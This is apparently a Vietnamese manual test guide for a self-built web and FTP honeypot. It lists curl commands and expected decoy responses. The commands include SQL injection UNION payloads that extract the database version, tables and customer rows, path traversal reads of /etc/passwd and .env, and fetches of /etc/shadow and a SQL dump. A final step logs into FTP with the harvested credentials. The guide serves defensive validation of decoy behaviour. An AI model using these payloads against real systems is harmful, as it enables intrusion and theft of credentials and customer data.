# Các lệnh test tay trên Kali

Đây là các request tương ứng với bộ `validation/capture_outputs.py` và các trường hợp HTTP/FTP trong `test_migrated_http.py`, chuyển thành lệnh riêng để thao tác tay. Không phải script tự động. Honeypot đã chạy trên 192.168.151.103, HTTP gateway 8080 và FTP 21.

Chạy lần lượt từ cùng máy Kali. Không restart honeypot giữa bước đọc .env và đăng nhập FTP. Tài nguyên HTTP đã nhận diện được ưu tiên trả nội dung dù Q-learning chọn banner/guided; action SLOW_RESPONSE vẫn thêm độ trễ. API cũ có `/api/v1` vẫn được giữ làm alias.

## 1. Các request trong bộ đối chiếu

### 1. robots.txt

```bash
curl -i --max-time 10 'http://192.168.151.103:8080/robots.txt'
```

Kỳ vọng nhánh nội dung: 404 HTML Not Found. Catalog hiện không có robots.txt.

### 2. Danh sách sản phẩm

```bash
curl -i --max-time 10 'http://192.168.151.103:8080/api/products'
```

Kỳ vọng: 200 JSON, total=4.

### 3. Tìm sản phẩm Dell

```bash
curl -iG --max-time 10 'http://192.168.151.103:8080/api/search' --data-urlencode 'q=Dell'
```

Kỳ vọng: 200 JSON, total=1, Dell PowerEdge R750 Server.

### 4. SQL trần trong ô tìm kiếm

```bash
curl -iG --max-time 10 'http://192.168.151.103:8080/api/search' --data-urlencode 'q=SHOW TABLES'
```

Kỳ vọng: 200, `{"data": [], "total": 0}`; không thực thi SHOW TABLES như truy vấn quản trị.

### 5. SQLi lấy version/database/user

```bash
curl -iG --max-time 10 'http://192.168.151.103:8080/api/search' --data-urlencode "q=zz' UNION SELECT 1,@@version,database(),current_user(),NULL -- "
```

Kỳ vọng: 200, name=10.11.7-MariaDB-2ubuntu2, price=nexstore_db, description=app_nexstore@localhost. Giữ khoảng trắng sau `--` trong dấu nháy.

### 6. SQLi liệt kê bảng

```bash
curl -iG --max-time 10 'http://192.168.151.103:8080/api/search' --data-urlencode "q=zz' UNION SELECT 1,table_name,table_rows,NULL,NULL FROM information_schema.tables -- "
```

Kỳ vọng: JSON tên bảng/số dòng, ánh xạ lần lượt vào name/price.

### 7. SQLi lấy customers

```bash
curl -iG --max-time 10 'http://192.168.151.103:8080/api/search' --data-urlencode "q=zz' UNION SELECT customer_id,company_name,contact_email,tax_id,contact_phone FROM tbl_customers -- "
```

Kỳ vọng: 200, total=4; An Phat, Binh Minh, Thanh Cong, Dong Nam. Dữ liệu giả nằm trong các cột id/name/price/description/category của API sản phẩm.

### 8. SQLi sai số cột

```bash
curl -iG --max-time 10 'http://192.168.151.103:8080/api/search' --data-urlencode "q=zz' UNION SELECT 1,2 -- "
```

Kỳ vọng: 500, `{"error": "Internal server error"}`.

### 9. Path traversal đọc passwd

```bash
curl -iG --max-time 10 'http://192.168.151.103:8080/download' --data-urlencode 'file=../../../../etc/passwd'
```

Kỳ vọng: 200, passwd giả có root/www-data/mysql.

### 10. Path traversal đọc .env

```bash
curl -iG --max-time 10 'http://192.168.151.103:8080/download' --data-urlencode 'file=../.env'
```

Kỳ vọng: 200, cấu hình NexStore, DB_USERNAME/DB_PASSWORD, FTP_USERNAME/FTP_PASSWORD, BACKUP_FILE và CUSTOMER_EXPORT. Ghi lại cặp FTP để dùng ở phần 3; không dùng cặp DB.

### 11. Git config giả

```bash
curl -i --max-time 10 'http://192.168.151.103:8080/.git/config'
```

Kỳ vọng: 200, cấu hình Git và đường dẫn .env/backup.

### 12. CSV khách hàng

```bash
curl -i --max-time 10 'http://192.168.151.103:8080/exports/customers.csv'
```

Kỳ vọng: 200, text/csv, Content-Disposition attachment; nội dung CSV khách hàng giả.

### 13. SQL dump

```bash
curl -i --max-time 10 'http://192.168.151.103:8080/backup.sql'
```

Kỳ vọng: 200, application/sql, attachment; CREATE TABLE/INSERT của dữ liệu mồi.

### 14. Shadow giả

```bash
curl -i --max-time 10 'http://192.168.151.103:8080/etc/shadow'
```

Kỳ vọng hiện tại: 200 và:

```text
root:!:20000:0:99999:7:::
www-data:!:20000:0:99999:7:::
mysql:!:20000:0:99999:7:::
```

### 15. File không tồn tại

```bash
curl -iG --max-time 10 'http://192.168.151.103:8080/download' --data-urlencode 'file=../missing.txt'
```

Kỳ vọng: 404 HTML Not Found.

## 2. Các ca HTTP bổ sung trong test tích hợp

HEAD chỉ nhận header, không nhận body:

```bash
curl -I --max-time 10 'http://192.168.151.103:8080/exports/customers.csv'
```

Thiếu tham số file, kỳ vọng 400:

```bash
curl -i --max-time 10 'http://192.168.151.103:8080/download'
```

POST vào file chỉ đọc, kỳ vọng 405:

```bash
curl -i -X POST --max-time 10 'http://192.168.151.103:8080/etc/passwd'
```

Đường dẫn lạ, kỳ vọng nhánh nội dung 404:

```bash
curl -i --max-time 10 'http://192.168.151.103:8080/not-found'
```

Test tự động còn gửi body 20.000 byte để kiểm tra 413; ca đó cần chuẩn bị dữ liệu nên không đưa thành script sinh payload ở đây.

## 3. FTP dùng tài khoản vừa lấy từ .env

```bash
ftp 192.168.151.103
```

Tại prompt Name nhập giá trị FTP_USERNAME, tại Password nhập FTP_PASSWORD. Không dùng `127.0.0.1` trong file mồi làm địa chỉ kết nối từ Kali.

Kỳ vọng banner 220, yêu cầu mật khẩu 331, đăng nhập thành công 230. Sau đó nhập từng lệnh:

```text
pwd
quit
```

Kỳ vọng:

```text
257 "/var/www/html" is the current directory
221 Goodbye.
```

Test socket tự động gửi đúng USER → PASS → PWD → QUIT. Chương trình ftp của Kali có thể tự gửi thêm lệnh khi kết nối, nên transcript có thể có thêm dòng. Không dùng ls/get làm tiêu chí của test này: honeypot chưa có FTP data channel.

## 4. Phần nào không thể thay bằng curl/ftp

Test cấu trúc AST, seed/cache, manager mới mô phỏng restart, ép từng AdaptiveAction và đếm trực tiếp dòng telemetry là kiểm tra nội bộ Python. Các lệnh Kali ở trên kiểm tra hành vi qua mạng; không tái hiện toàn bộ 68 test/672 subtest. Nmap/dirsearch không nằm trong bộ script đã chạy nên không liệt kê như kết quả đã kiểm chứng.

Quan sát terminal máy honeypot để đối chiếu rules/stage/action và phản hồi của từng request. File được khớp chính xác trước, rồi mới khớp hậu tố trong catalog: `/download?file=../../old/.env` hoặc `/old/site/config.php`. Tên gần giống như `.env.bak` không khớp `.env`. SQL hỗ trợ tiền tố khác nhau trước `UNION SELECT`, ví dụ `zz') UNION SELECT 1,@@version,database(),current_user(),NULL -- `.
